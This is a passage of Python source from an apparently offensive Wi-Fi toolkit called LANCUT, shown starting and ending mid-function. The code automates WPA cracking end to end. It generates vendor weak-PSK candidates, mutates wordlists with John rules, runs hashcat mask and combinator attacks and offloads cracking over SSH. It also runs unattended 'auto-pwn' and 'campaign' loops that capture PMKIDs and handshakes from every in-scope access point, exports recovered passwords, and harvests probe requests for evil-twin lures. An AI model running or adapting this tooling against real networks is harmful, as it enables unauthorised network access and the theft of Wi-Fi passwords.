    hexb = re.sub(r"[^0-9A-Fa-f]", "", bssid or "")
    if len(hexb) == 12:
        cmd += ["-b", hexb]
    cmd += ["--netgear", "--spectrum", "--digit10", "--phome", "--tenda",
            "--ee", "--eeupper", "--alticeoptimum", "--asus", "--weakpass",
            "--simple", "--usdate", "--eudate", "--wpskeys"]
    out_path = os.path.join(workdir, "_hcxpsk.txt")
    seen = set()
    try:
        p = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                             stderr=subprocess.DEVNULL, text=True)
    except OSError:
        return None
    try:
        with open(out_path, "w", encoding="utf-8") as fh:
            for line in p.stdout:
                w = line.strip()
                if 8 <= len(w) <= 63 and w not in seen:
                    seen.add(w)
                    fh.write(w + "\n")
                    if len(seen) >= cap:
                        break
    except (OSError, ValueError):
        pass
    finally:
        try:
            p.terminate()
            p.wait(timeout=3)
        except Exception:        # noqa: BLE001
            try:
                p.kill()
            except Exception:    # noqa: BLE001
                pass
    return out_path if seen else None


def john_mutate(workdir, wordlist, rules="l33t", cap=200000):
    """Mutate a wordlist through John the Ripper's rule engine (real `john
    --rules --stdout`) — a third mutation source beside hashcat rules. Returns a
    candidate file path or None. Bounded so it can't run away."""
    if not shutil.which("john") or not (wordlist and os.path.exists(wordlist)):
        return None
    out = os.path.join(workdir, "_john_mut.txt")
    try:
        with open(out, "w", encoding="utf-8") as fh:
            subprocess.run(["john", f"--wordlist={wordlist}", f"--rules={rules}",
                            "--stdout"], stdout=fh, stderr=subprocess.DEVNULL,
                           timeout=120)
        if os.path.exists(out) and os.path.getsize(out) > 0:
            with open(out, encoding="utf-8", errors="ignore") as fh:
                lines = fh.readlines()[:cap]        # cap so it can't run away
            with open(out, "w", encoding="utf-8") as fh:
                fh.writelines(lines)
            return out
    except (OSError, subprocess.SubprocessError):
        pass
    return None


def do_cracklab(state):
    """Crack Lab — advanced offline attacks beyond the smart pipeline: hashcat
    benchmark, custom masks, combinator, John-rule mutation, ISP/vendor weak-PSK
    generation, bulk convert, and potfile export/import. All offline, zero TX."""
    tools = state["tools"]
    while True:
        _clear_screen()
        spd = state.get("_hc_speed")
        spdtxt = f" · ~{spd:,} H/s" if spd else ""
        _top("// CRACK LAB", f"{GHOST}{hc_device_desc(state)}{spdtxt}{RESET}")
        _bot()
        print(f"  {NEON_CYAN}1{RESET} Benchmark (hashcat -m 22000 speed)")
        print(f"  {NEON_CYAN}2{RESET} Custom mask attack  {GHOST}(-a 3){RESET}")
        print(f"  {NEON_CYAN}3{RESET} Combinator  {GHOST}(two wordlists, -a 1){RESET}")
        print(f"  {NEON_CYAN}4{RESET} John-rule mutate a wordlist → crack")
        print(f"  {NEON_CYAN}5{RESET} ISP/vendor weak-PSK generate → crack  "
              f"{GHOST}(hcxpsktool){RESET}")
        print(f"  {NEON_CYAN}6{RESET} Bulk convert every capture → .hc22000")
        print(f"  {NEON_CYAN}7{RESET} Export recovered keys  {GHOST}(CSV + JSON){RESET}")
        print(f"  {NEON_CYAN}8{RESET} Import / merge an external potfile")
        print(f"  {NEON_CYAN}9{RESET} Filter a capture by ESSID  {GHOST}(hcxhashtool "
              f"— isolate one AP from a harvest){RESET}")
        print(f"  {NEON_CYAN}10{RESET} Auto-crack watcher  {GHOST}(crack new captures "
              f"as they land){RESET}")
        print(f"  {NEON_CYAN}11{RESET} Resume an interrupted hashcat session  "
              f"{GHOST}(--restore){RESET}")
        print(f"  {NEON_CYAN}12{RESET} Prune empty captures  "
              f"{GHOST}(delete .cap with no handshake/PMKID){RESET}")
        _bstate = f"{NEON_GREEN}ON{RESET}" if state.get("hc_brain") else f"{GHOST}off{RESET}"
        print(f"  {NEON_CYAN}13{RESET} Hashcat brain: {_bstate}  "
              f"{GHOST}(remember tried candidates → faster repeat crack-all){RESET}")
        _rtxt = (f"{GHOST}({state['remote_host']}){RESET}"
                 if state.get("remote_host") else "")
        print(f"  {NEON_CYAN}14{RESET} Remote GPU offload {_rtxt} {GHOST}— crack on a "
              f"beefier box over SSH while the ALFA keeps capturing{RESET}")
        _ac = f"{NEON_GREEN}ON{RESET}" if state.get("auto_crack") else f"{GHOST}off{RESET}"
        _ar = f"{NEON_GREEN}ON{RESET}" if state.get("auto_resume") else f"{GHOST}off{RESET}"
        print(f"  {NEON_CYAN}15{RESET} Auto-crack new captures: {_ac}  "
              f"{GHOST}(crack the instant a capture lands, no prompt){RESET}")
        print(f"  {NEON_CYAN}16{RESET} Auto-resume at launch: {_ar}  "
              f"{GHOST}(continue an interrupted crack on startup){RESET}")
        c = ask("choice (Enter = back)", default="").strip()
        if not c:
            return
        try:
            if c == "1":
                _cl_benchmark(tools)
            elif c == "2":
                _cl_custom_mask(state)
            elif c == "3":
                _cl_combinator(state)
            elif c == "4":
                _cl_john(state)
            elif c == "5":
                _cl_hcxpsk(state)
            elif c == "6":
                _cl_bulk_convert(state)
            elif c == "7":
                _cl_export_keys(state)
            elif c == "8":
                _cl_import_potfile(state)
            elif c == "9":
                _cl_hashfilter(state)
            elif c == "10":
                _cl_watch(state)
            elif c == "11":
                _cl_resume(state)
            elif c == "12":
                prune_captures(state)
            elif c == "13":
                state["hc_brain"] = not state.get("hc_brain")
                if state["hc_brain"]:
                    if shutil.which("hashcat") and _brain_start():
                        _brain_stop()      # probe only — confirm it really works
                        ok("hashcat brain ENABLED — repeat crack-all passes skip "
                           "candidates already tried. Saved to settings.")
                    else:
                        state["hc_brain"] = False
                        warn("this hashcat build can't start a brain server — "
                             "left OFF (nothing faked).")
                else:
                    info("hashcat brain disabled.")
                save_settings(state)
            elif c == "14":
                _cl_remote_offload(state)
            elif c == "15":
                state["auto_crack"] = not state.get("auto_crack")
                save_settings(state)
                ok(f"auto-crack {'ENABLED' if state['auto_crack'] else 'disabled'}")
            elif c == "16":
                state["auto_resume"] = not state.get("auto_resume")
                save_settings(state)
                ok(f"auto-resume {'ENABLED' if state['auto_resume'] else 'disabled'}")
        except KeyboardInterrupt:
            warn("stopped")
        ask("press Enter", default="")


def _cl_remote_offload(state):
    """Offload cracking to a beefier GPU box over SSH: merge your captures into one
    .hc22000, copy it up, run hashcat THERE against a wordlist on that box, then
    pull the recovered keys back into your local potfile + Results. Your laptop and
    ALFA keep capturing while the rig cracks. Real SSH/SCP (key auth) — nothing is
    faked: a key only appears if the remote hashcat actually recovered it, and we
    verify the host is reachable and has hashcat before sending anything."""
    import shlex
    tools = state["tools"]
    if not (shutil.which("ssh") and shutil.which("scp")):
        err("ssh + scp are required for remote offload.")
        return
    if not tools.get("hcxpcapngtool"):
        err("hcxpcapngtool is needed to build the .hc22000 to send.")
        return
    host = ask("remote SSH target (user@host, blank = cancel)",
               default=state.get("remote_host", "")).strip()
    if not host:
        info("cancelled")
        return
    info(f"checking {host} over SSH (needs working key auth) …")
    try:
        chk = subprocess.run(
            ["ssh", "-o", "BatchMode=yes", "-o", "ConnectTimeout=8", host,
             "command -v hashcat || echo NO_HASHCAT"],
            capture_output=True, text=True, timeout=25)
    except (OSError, subprocess.SubprocessError) as e:
        err(f"SSH failed: {e}")
        return
    if chk.returncode != 0:
        err(f"can't reach {host} (set up key auth first): "
            f"{(chk.stderr or '').strip()[:140]}")
        return
    if "NO_HASHCAT" in chk.stdout:
        err("that box has no hashcat in PATH — install it there first.")
        return
    state["remote_host"] = host
    save_settings(state)
    caps = list_captures(state["workdir"])
    if not caps:
        warn("no captures to crack")
        return
    hc, n = _merge_captures_to_hc(state, caps)
    if not hc or not n:
        warn("no crackable hashes (handshake/PMKID) in your captures")
        return
    rwl = ask("remote wordlist path on that box",
              default="/usr/share/wordlists/rockyou.txt").strip()
    rdir = "/tmp/lancut_remote"
    base = os.path.basename(hc)
    pot = f"{rdir}/lancut.pot"
    info(f"copying {BOLD}{n}{RESET} hash(es) → {host}:{rdir}/ …")
    subprocess.run(["ssh", host, f"mkdir -p {rdir}"], timeout=25)
    if subprocess.run(["scp", "-q", hc, f"{host}:{rdir}/{base}"]).returncode != 0:
        err("scp of the hash file failed")
        return
    ok("cracking on the remote GPU now — runs THERE; this waits for the result "
       f"{GHOST}(Ctrl-C stops waiting; the remote job keeps running){RESET} …")
    remote = (f"cd {shlex.quote(rdir)} && hashcat -m 22000 -w 3 "
              f"--potfile-path {shlex.quote(pot)} {shlex.quote(base)} "
              f"{shlex.quote(rwl)} ; hashcat -m 22000 "
              f"--potfile-path {shlex.quote(pot)} --show {shlex.quote(base)}")
    try:
        res = subprocess.run(["ssh", host, remote], capture_output=True, text=True)
    except KeyboardInterrupt:
        warn("stopped waiting — remote job continues; re-run later to collect.")
        return
    got = [ln for ln in (res.stdout or "").splitlines()
           if ln.count("*") >= 1 and ":" in ln]
    if got:
        pf = _potfile_path()
        try:
            with open(pf, "a", encoding="utf-8") as fh:
                for ln in got:
                    fh.write(ln.strip() + "\n")
        except OSError:
            pass
        ok(f"{BOLD}{GREEN}remote crack recovered {len(got)} key(s){RESET} — merged "
           f"into your potfile (see Results, r):")
        for ln in got[:20]:
            e, pw = _parse_potline(ln.strip())
            print(f"    {NEON_PURPLE}{e:<22}{RESET} {NEON_GREEN}{BOLD}{pw}{RESET}")
        notify("LANCUT — remote crack", f"{len(got)} key(s) from {host}")
    else:
        warn("remote hashcat recovered nothing with that wordlist "
             "(try a bigger list on the rig)")


def prune_captures(state):
    """Delete capture files with NO crackable content (no handshake, no PMKID) so
    the workdir stays lean and batched crack-all runs faster. Keeps every capture
    that has a real handshake/PMKID, plus all keys/reports/wordlists. Lists what it
    will remove and ASKS first; only ever touches capture files + their airodump
    sidecars — never a key, report, or wordlist."""
    wd = state["workdir"]
    caps = list_captures(wd)
    if not caps:
        info("no capture files to prune.")
        return
    info(f"checking {len(caps)} capture(s) for crackable content "
         f"{GHOST}(this can take a moment on a big folder){RESET} …")
    junk = [c for c in caps if not has_crackable(c, None)]
    if not junk:
        ok("every capture has a handshake/PMKID — nothing to prune.")
        return
    print()
    for c in junk:
        print(f"    {NEON_YELLOW}·{RESET} {os.path.basename(c)} "
              f"{GHOST}(no handshake/PMKID){RESET}")
    if not ask(f"delete {len(junk)} empty capture(s) + their sidecars? [y/N]",
               default="n").lower().startswith("y"):
        info("prune cancelled — nothing deleted.")
        return
    removed = 0
    for c in junk:
        base = os.path.splitext(c)[0]
        for ext in (".cap", ".pcapng", ".csv", ".kismet.csv", ".kismet.netxml",
                    ".log.csv"):
            p = base + ext
            if os.path.exists(p):
                try:
                    os.remove(p)
                    removed += 1
                except OSError:
                    pass
    ok(f"pruned {len(junk)} empty capture(s) ({removed} file(s) removed) — keys, "
       f"reports and crackable captures kept.")


def _pending_hc_sessions():
    """Interrupted hashcat sessions (newest .restore first), or []."""
    sdir = os.path.expanduser("~/.local/share/hashcat/sessions")
    return sorted(glob.glob(os.path.join(sdir, "*.restore")),
                  key=os.path.getmtime, reverse=True)


def _auto_resume_sessions(state):
    """At launch: if one of OUR crack runs was interrupted (Ctrl-C/reboot), resume
    it automatically when auto-resume is on, else surface a one-line notice
    pointing at Crack Lab → 11. Only lancut_* sessions are touched (never someone
    else's), and nothing is faked — resume uses real hashcat --restore."""
    if not shutil.which("hashcat"):
        return
    ours = [r for r in _pending_hc_sessions()
            if os.path.basename(r).startswith("lancut")]
    if not ours:
        return
    if state.get("auto_resume"):
        name = os.path.basename(ours[0])[:-8]
        info(f"auto-resume: continuing interrupted crack {BOLD}{name}{RESET} "
             f"{GHOST}(Ctrl-C to skip){RESET} …")
        try:
            subprocess.run(["hashcat", "--session", name, "--restore"])
        except KeyboardInterrupt:
            warn("skipped auto-resume")
    else:
        names = ", ".join(os.path.basename(r)[:-8] for r in ours[:3])
        info(f"{NEON_YELLOW}interrupted crack session(s){RESET}: {names} "
             f"{GHOST}— Crack Lab (d) → 11 to resume (or enable auto-resume){RESET}")


def _cl_resume(state):
    """Resume a hashcat run that was interrupted (Ctrl-C / reboot / power loss)
    EXACTLY where it stopped, from its .restore file. Real hashcat --restore — a
    long GPU run no longer has to start over. Nothing faked: if there's no restore
    file, it says so."""
    if not shutil.which("hashcat"):
        warn("hashcat not installed")
        return
    sdir = os.path.expanduser("~/.local/share/hashcat/sessions")
    rfs = sorted(glob.glob(os.path.join(sdir, "*.restore")),
                 key=os.path.getmtime, reverse=True)
    if not rfs:
        info("no interrupted hashcat sessions found to resume "
             "(a session appears here only after one is stopped mid-run).")
        return
    print()
    info("interrupted sessions (newest first):")
    for i, r in enumerate(rfs, 1):
        nm = os.path.basename(r)[:-len(".restore")]
        age = _fmt_eta(time.time() - os.path.getmtime(r))
        print(f"    {BOLD}{i:>2}{RESET}  {nm:<24} {GHOST}stopped {age} ago{RESET}")
    name = os.path.basename(rfs[ask_int("resume which", 1, len(rfs),
                                        default=1) - 1])[:-len(".restore")]
    info(f"resuming session '{BOLD}{name}{RESET}' — {CYAN}Ctrl-C to stop{RESET} …")
    # hashcat prints its own Status/Cracked lines; it restores the exact hash file
    # and position from the .restore, so the recovered key shows in its output and
    # lands in the potfile (Crack Lab → 7 exports it).
    subprocess.run(["hashcat", "--session", name, "--restore"])
    notify("LANCUT — resumed crack finished", name)


def _cl_benchmark(tools):
    if not tools.get("hashcat"):
        warn("hashcat not installed"); return
    info("hashcat WPA (-m 22000) benchmark — your real crack speed:")
    subprocess.run(["hashcat", "-b", "-m", "22000"])


def _cl_custom_mask(state):
    hc = _pick_hc(state)
    if not hc:
        return
    info("mask chars: ?d digit ?l lower ?u upper ?s symbol ?a all · "
         "example 8 digits = ?d?d?d?d?d?d?d?d")
    mask = ask("enter hashcat mask", default="?d?d?d?d?d?d?d?d").strip()
    if not mask:
        return
    ks = _mask_keyspace(["-a", "3", mask])
    if ks:
        spd = hc_speed(state)
        eta = f" · {GHOST}≈{_fmt_eta(ks / spd)}{RESET}" if spd else ""
        info(f"{ks:,} candidate(s){eta}")
    subprocess.run(["hashcat", "-m", "22000", "-a", "3", "-w", "3",
                    "--session", "lancut_mask",
                    "--status", "--status-timer", "10", hc, mask, "-O"])
    out = _hc_show(hc)
    (ok if out else warn)(out or "not cracked with that mask")


def _cl_combinator(state):
    hc = _pick_hc(state)
    if not hc:
        return
    ranked = find_wordlists()
    if len(ranked) < 1:
        warn("need wordlists on disk"); return
    wls = [p for p, _s in ranked][:12]
    for i, p in enumerate(wls, 1):
        print(f"  {i:>2}  {os.path.basename(p)}")
    a = ask_int("left wordlist #", 1, len(wls), default=1) - 1
    b = ask_int("right wordlist #", 1, len(wls), default=min(2, len(wls))) - 1
    subprocess.run(["hashcat", "-m", "22000", "-a", "1", "-w", "3",
                    "--session", "lancut_comb",
                    "--status", "--status-timer", "10", hc, wls[a], wls[b]])
    out = _hc_show(hc)
    (ok if out else warn)(out or "not cracked by combinator")


def _cl_john(state):
    hc = _pick_hc(state)
    if not hc:
        return
    if not shutil.which("john"):
        warn("john (John the Ripper) not installed"); return
    ranked = find_wordlists()
    if not ranked:
        warn("need a wordlist on disk"); return
    wl = ranked[0][0]
    rule = ask("john rule set (l33t / all / korelogic)", default="l33t").strip() or "l33t"
    info(f"mutating {os.path.basename(wl)} through john --rules={rule} …")
    mut = john_mutate(state["workdir"], wl, rule)
    if not mut:
        warn("john produced no candidates"); return
    subprocess.run(["hashcat", "-m", "22000", "-a", "0", "-w", "3",
                    "--status", "--status-timer", "15", hc, mut])
    out = _hc_show(hc)
    (ok if out else warn)(out or "not cracked by john-mutated list")
    try:
        os.remove(mut)
    except OSError:
        pass


def _cl_hcxpsk(state):
    hc = _pick_hc(state)
    if not hc:
        return
    bssid, essid = _read_hc_meta(hc)
    if not essid:
        essid = ask("target ESSID", default="").strip()
    info(f"generating ISP/vendor weak-PSK candidates for '{essid}' …")
    wl = hcx_psk_candidates(state["workdir"], essid, bssid)
    if not wl:
        warn("hcxpsktool produced nothing (or not installed)"); return
    with open(wl, encoding="utf-8", errors="ignore") as _f:
        n = sum(1 for _ in _f)
    info(f"{n} candidates → cracking")
    subprocess.run(["hashcat", "-m", "22000", "-a", "0", "-w", "3",
                    "--status", "--status-timer", "15", hc, wl])
    out = _hc_show(hc)
    (ok if out else warn)(out or "not cracked by weak-PSK set")
    try:
        os.remove(wl)
    except OSError:
        pass


def _cl_hashfilter(state):
    """Isolate ONE AP's hashes from a big harvest capture with hcxhashtool, then
    crack just that — fast when a pcap holds dozens of networks."""
    if not shutil.which("hcxhashtool"):
        warn("hcxhashtool not installed (sudo pacman -S hcxtools)"); return
    hc = _pick_hc(state)
    if not hc:
        return
    essid = ask("ESSID to isolate", default="").strip()
    if not essid:
        return
    filt = os.path.join(state["workdir"], "_filtered.22000")
    r = subprocess.run(["hcxhashtool", "-i", hc, "--essid-partx=" + essid,
                        "-o", filt], capture_output=True, text=True)
    if not (os.path.exists(filt) and os.path.getsize(filt) > 0):
        warn(f"no hashes matched ESSID '{essid}' in that capture.")
        tail = (r.stdout or "").strip().splitlines()
        if tail:
            info(tail[-1])
        return
    n = sum(1 for _ in open(filt, encoding="utf-8", errors="ignore"))
    info(f"{n} hash line(s) for '{essid}' → cracking")
    subprocess.run(["hashcat", "-m", "22000", "-a", "0", "-w", "3",
                    "--status", "--status-timer", "15", filt] +
                   ([p for p, _s in find_wordlists()[:1]] or []))
    out = _hc_show(filt)
    (ok if out else warn)(out or "not cracked (try Smart crack / a bigger list)")
    try:
        os.remove(filt)
    except OSError:
        pass


def _cl_watch(state):
    """Auto-crack watcher — watch the workdir and run the smart pipeline on every
    NEW capture the moment it lands (handy while a capture/harvest runs in another
    terminal). Ctrl-C stops. Only cracks files it hasn't already handled."""
    import time as _t
    seen = set(list_captures(state["workdir"]))
    info(f"watching {state['workdir']} for new captures — {CYAN}Ctrl-C to stop{RESET} "
         f"{GHOST}({len(seen)} already present, skipped){RESET}")
    try:
        while True:
            for c in list_captures(state["workdir"]):
                if c in seen:
                    continue
                seen.add(c)
                if has_crackable(c, None):
                    ok(f"new capture: {os.path.basename(c)} → cracking")
                    smart_crack(state, c)
                else:
                    info(f"new file {os.path.basename(c)} — no handshake/PMKID yet")
            _t.sleep(3)
    except KeyboardInterrupt:
        warn("watcher stopped")


def _cl_bulk_convert(state):
    caps = list_captures(state["workdir"])
    if not caps:
        warn("no captures in the workdir"); return
    tools = state["tools"]
    done = 0
    for c in caps:
        hc = convert_to_hc22000(c, tools, state)
        if hc:
            done += 1
    ok(f"converted {done}/{len(caps)} capture(s) to .hc22000")


def _cl_export_keys(state):
    import json as _json
    # gather from the hashcat potfile + WPS results — real recoveries only
    rows = []
    seen = set()
    pf = _potfile_path()
    if pf and os.path.exists(pf):
        with open(pf, encoding="utf-8", errors="ignore") as fh:
            for ln in fh:
                e, pw = _parse_potline(ln.strip())
                if pw and (e, pw) not in seen:
                    seen.add((e, pw)); rows.append({"essid": e, "password": pw,
                                                    "source": "handshake/PMKID"})
    for rec in load_wps_results(state["workdir"]):
        pw = rec.get("psk")
        e = rec.get("essid", "")
        if pw and (e, pw) not in seen:
            seen.add((e, pw)); rows.append({"essid": e, "password": pw,
                                            "source": "WPS"})
    if not rows:
        warn("no recovered keys to export yet"); return
    base = os.path.join(state["workdir"], "recovered_keys")
    with open(base + ".json", "w", encoding="utf-8") as fh:
        _json.dump(rows, fh, indent=2)
    with open(base + ".csv", "w", encoding="utf-8") as fh:
        fh.write("essid,password,source\n")
        for r in rows:
            fh.write(",".join(_csv_cell(r[k]) for k in ("essid", "password", "source")) + "\n")
    ok(f"exported {len(rows)} key(s) → {base}.csv and {base}.json")


def _cl_import_potfile(state):
    src = ask("path to a potfile to merge", default="").strip()
    if not src or not os.path.exists(src):
        warn("file not found"); return
    dst = _potfile_path()
    if not dst:
        warn("could not locate the hashcat potfile"); return
    os.makedirs(os.path.dirname(dst), exist_ok=True)
    existing = set()
    if os.path.exists(dst):
        with open(dst, encoding="utf-8", errors="ignore") as fh:
            existing = set(l.rstrip("\n") for l in fh)
    added = 0
    with open(src, encoding="utf-8", errors="ignore") as fh, \
            open(dst, "a", encoding="utf-8") as out:
        for ln in fh:
            ln = ln.rstrip("\n")
            if ln and ln not in existing:
                out.write(ln + "\n"); existing.add(ln); added += 1
    ok(f"merged {added} new line(s) into the potfile")


def _potfile_path():
    """Best-known hashcat potfile location on this box."""
    for p in (os.path.expanduser("~/.local/share/hashcat/hashcat.potfile"),
              os.path.expanduser("~/.hashcat/hashcat.potfile")):
        if os.path.exists(os.path.dirname(p)):
            return p
    return os.path.expanduser("~/.local/share/hashcat/hashcat.potfile")


def _pick_hc(state):
    """Pick a capture and convert it to .hc22000 for an advanced crack mode."""
    cap = pick_capture(state["workdir"])
    if not cap:
        return None
    if cap.endswith(".hc22000"):
        return cap
    return convert_to_hc22000(cap, state["tools"], state)


def _potfile_bssids():
    """Set of BSSIDs already cracked (from the potfile) — to detect NEW keys."""
    out = set()
    pf = _potfile_path()
    if pf and os.path.exists(pf):
        try:
            with open(pf, encoding="utf-8", errors="ignore") as fh:
                for ln in fh:
                    b = _potline_bssid(ln)
                    if b:
                        out.add(b)
        except OSError:
            pass
    return out


def do_campaign(state):
    """LIGHTS-OUT CAMPAIGN — one key, walk away. Loops until a time budget:
    recall disk APs → scan → auto-score targets (easy wins first) → clientless
    PMKID-FIRST capture across scope → batched offline crack (hashcat brain if on)
    → desktop-notify on every NEW key → repeat. PMKID-first means PMF-proof and no
    deauth needed. Strictly in-scope and never fakes a key; Ctrl-C stops cleanly
    and keeps everything already captured/cracked. Watch it live in the dashboard
    (Results → d)."""
    tools = state["tools"]
    if state.get("offline"):
        warn("campaign needs a live radio.")
        return
    if not (tools.get("hashcat") or tools.get("aircrack-ng")):
        warn("need hashcat or aircrack-ng to crack.")
        return
    if not tools.get("hcxdumptool"):
        warn("campaign uses clientless PMKID capture — needs hcxdumptool.")
        info("install:  sudo pacman -S hcxdumptool hcxtools")
        return
    if injection_blocked(state, "PMKID campaign"):
        return
    mins = ask_int("campaign length in minutes (0 = one pass, max 24h)",
                   0, 1440, default=0)
    deadline = time.time() + mins * 60 if mins else None
    per_tgt = ask_int("seconds per target across the escalation ladder (30-180)",
                      30, 180, default=60)
    info(f"{BOLD}LIGHTS-OUT CAMPAIGN{RESET} — escalation ladder · scoped · auto-crack"
         f"{' · brain' if state.get('hc_brain') else ''}. "
         f"{CYAN}Ctrl-C to stop.{RESET}")
    rounds = 0
    known = _potfile_bssids()
    bg = _bg_harvest_start(state)        # 3rd radio harvests all run long, free
    try:
        while True:
            rounds += 1
            info(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}ROUND {rounds}{RESET}")
            absorb_disk_aps(state, announce=False)
            if state.get("auto_range"):
                _auto_range_profile(state, state.get("aps"))
            aps, _ = scan(state["iface"],
                          max(12, int(state.get("scan_secs", 20))),
                          state["workdir"], band=state.get("band", "abg"))
            state["aps"] = _merge_aps(state.get("aps", []), aps)
            _save_scan(state)
            targets = [a for a in sorted(state["aps"],
                                         key=lambda x: _target_score(x, state),
                                         reverse=True)
                       if classify_security(a)["psk_crackable"]
                       and in_scope(state, a)
                       and str(a.get("channel", "")).isdigit()]
            info(f"{len(targets)} in-scope PSK target(s) — escalation ladder "
                 f"({per_tgt}s each, easy-wins-first) …")
            for ap in targets:
                if deadline and time.time() >= deadline:
                    break
                print(f"    {NEON_PURPLE}{(ap.get('essid') or ap['bssid'])[:24]}"
                      f"{RESET} {GHOST}ch {ap.get('channel')}{RESET}")
                try:
                    _pwn_target(state, ap, per_tgt)   # WPS-first, else the ladder
                except Exception as exc:  # noqa: BLE001
                    warn(f"capture: {exc}")
            allcaps = list_captures(state["workdir"])
            if allcaps:
                essids = [a.get("essid", "") for a in targets]
                bssids = [a.get("bssid", "") for a in targets]
                crack_all_batched(state, allcaps, essids, bssids)
            now = _potfile_bssids()
            new = now - known
            if new:
                ok(f"round {rounds}: {BOLD}{GREEN}+{len(new)} new key(s){RESET}")
                notify("LANCUT campaign", f"{len(new)} new key(s) — round {rounds}")
                known = now
            else:
                info(f"round {rounds}: no new keys this pass")
            if not deadline or time.time() >= deadline:
                break
    except KeyboardInterrupt:
        pass
    finally:
        bg()
    ok(f"campaign finished — {rounds} round(s) · {len(known)} key(s) total in the "
       f"potfile. See Results (r) / Report (o).")
    ask("press Enter to return to the panel", default="")


def do_autopwn(state):
    """AUTO-PWN — one key: for every in-scope, PSK-crackable AP, grab the best
    capture it can (clientless PMKID FIRST — PMF-proof, no deauth; else a
    handshake) then crack offline. Strongest-first, honest skip list, no fakes."""
    tools = state["tools"]
    _clear_screen()
    _top("// AUTO-PWN", f"{GHOST}capture → crack, every target{RESET}")
    _bot()
    print(noise_line("y", state))
    if state.get("offline"):
        warn("Auto-pwn needs a live radio."); ask("press Enter", default=""); return
    if ask("mode: [a]uto-pwn once, or [c]ampaign (lights-out loop until a time "
           "budget)?", default="a").strip().lower().startswith("c"):
        do_campaign(state)
        return
    if not (tools.get("hashcat") or tools.get("aircrack-ng")):
        warn("need hashcat or aircrack-ng to crack."); ask("press Enter", default=""); return
    if not state.get("aps"):
        info("no scan yet — scanning first")
        do_scan(state)
    # Live capture flow: exclude stale disk-recall entries (imported from past
    # logs, no current signal) — chasing an AP that isn't on air wastes the air
    # budget. They stay available to the offline Crack-All. A disk entry refreshed
    # by a live scan (real power) is kept.
    targets = [a for a in state.get("aps", [])
               if classify_security(a)["psk_crackable"] and in_scope(state, a)
               and not (a.get("source") == "disk"
                        and not str(a.get("power", "")).strip())]
    # Easy-wins-first: WPS-unlocked / clients / signal / known-default vendors.
    targets.sort(key=lambda a: _target_score(a, state), reverse=True)
    if not targets:
        warn("no in-scope, PSK-crackable APs in the last scan."); ask("press Enter", default=""); return
    inj = state.get("injection") is True
    info(f"{len(targets)} crackable target(s). PMKID-first "
         f"{'(injection OK)' if inj else '(no injection → passive handshake)'}. "
         f"Capture every target, then crack them all in ONE batched pass.")
    budget_min = ask_int("time budget in minutes (0 = no limit, max 24h)", 0, 1440,
                         default=0)
    _deadline = time.time() + budget_min * 60 if budget_min else None
    if _deadline:
        info(f"unattended campaign — capturing for up to {budget_min} min, then "
             f"cracking what was grabbed. {CYAN}Ctrl-C to stop early.{RESET}")
    done, skipped, grabbed = [], [], []
    bg = _bg_harvest_start(state)        # 3rd radio collects everything else, free
    try:
      for ap in targets:
        if _deadline and time.time() >= _deadline:
            info(f"time budget reached — stopping capture at {len(grabbed)} "
                 f"grabbed; cracking those now.")
            break
        essid = ap.get("essid") or ap.get("bssid")
        print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}{essid}{RESET} "
              f"{GHOST}{ap['bssid']} · {channel_detail(ap)}{RESET}")
        # already cracked?
        have = _cap_for_ap(state, ap)
        if have and _cap_recovered_key(state, have, ap.get("essid"),
                                       ap.get("bssid")):
            ok("already recovered — skipping"); done.append(essid); continue
        # Shared fastest-win path: WPS Pixie first, else the escalation ladder.
        try:
            kind, val = _pwn_target(state, ap, 75 if inj else 45)
        except Exception as exc:  # noqa: BLE001
            kind, val = None, None; warn(f"capture: {exc}")
        if kind == "wps":
            ok(f"{BOLD}{GREEN}WPS PWNED{RESET} {essid} → {NEON_GREEN}{val}{RESET}")
            done.append(essid); continue
        if kind != "cap":
            warn("no capture yet — skipping"); skipped.append(essid); continue
        ok("capture acquired"); grabbed.append((ap, val))
    finally:
        bg()
    # One batched crack over EVERYTHING captured this run — shared GPU warm-up +
    # shared wordlist/mask passes, stops the moment all are recovered.
    if grabbed:
        print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}CRACKING {len(grabbed)} "
              f"CAPTURE(S) — ONE BATCHED PIPELINE{RESET}")
        recovered = crack_all_batched(
            state, [c for _a, c in grabbed],
            [a.get("essid", "") for a, _ in grabbed],
            [a.get("bssid", "") for a, _ in grabbed])
        for a, cap in grabbed:
            e = a.get("essid") or a.get("bssid")
            key = (recovered.get(_norm_mac(a.get("bssid")))
                   or _cap_recovered_key(state, cap, a.get("essid"),
                                         a.get("bssid")))
            if key:
                ok(f"{BOLD}{GREEN}PWNED{RESET} {e} → {NEON_GREEN}{key}{RESET}")
                done.append(e)
            else:
                skipped.append(e)
    print()
    ok(f"auto-pwn done — recovered/had: {len(done)}  ·  still need work: "
       f"{len(skipped)}")
    if skipped:
        info("not cracked: " + ", ".join(skipped))
    ask("press Enter to return to the panel", default="")


def do_probes(state):
    """Probe-request harvest — the SSIDs nearby devices are actively LOOKING for
    (their saved networks). Passive, receive-only. Reveals target names to clone
    for a known-beacon / evil-twin lure and maps who's around. Zero TX."""
    _clear_screen()
    _top("// PROBE HARVEST", f"{GHOST}SSIDs devices are searching for{RESET}")
    _bot()
    if state.get("offline") or not state.get("iface"):
        warn("needs a monitor-mode radio."); ask("press Enter", default=""); return
    secs = ask_int("listen seconds (15-300)", 15, 300, default=40)
    iface = state["iface"]
    prefix = os.path.join(state["workdir"], f"probes_{datetime.now():%Y%m%d_%H%M%S}")
    band = state.get("band", "abg")
    info(f"passively collecting probe requests for {secs}s "
         f"(hopping {('2.4+5GHz' if band in ('abg', 'all') else '2.4GHz')}) … "
         f"{CYAN}Ctrl-C to stop{RESET}")
    # Hop 2.4+5 GHz (was 2.4-only) so we hear phones probing on any band.
    dump = subprocess.Popen(
        ["airodump-ng"] + _airodump_band_args(iface, band) +
        ["-w", prefix, "--output-format", "csv", "--write-interval", "1", iface],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    def _count_probes(path):
        try:
            with open(path, encoding="utf-8", errors="ignore") as fh:
                body = fh.read()
        except OSError:
            return 0
        if "Station MAC" not in body:
            return 0
        seen = set()
        for line in body.split("Station MAC", 1)[1].splitlines()[1:]:
            cols = [c.strip() for c in line.split(",")]
            if len(cols) >= 7 and cols[6]:
                for s in cols[6].split(","):
                    if s.strip():
                        seen.add(s.strip())
        return len(seen)

    # Live feedback every second (the old version slept silently → looked frozen).
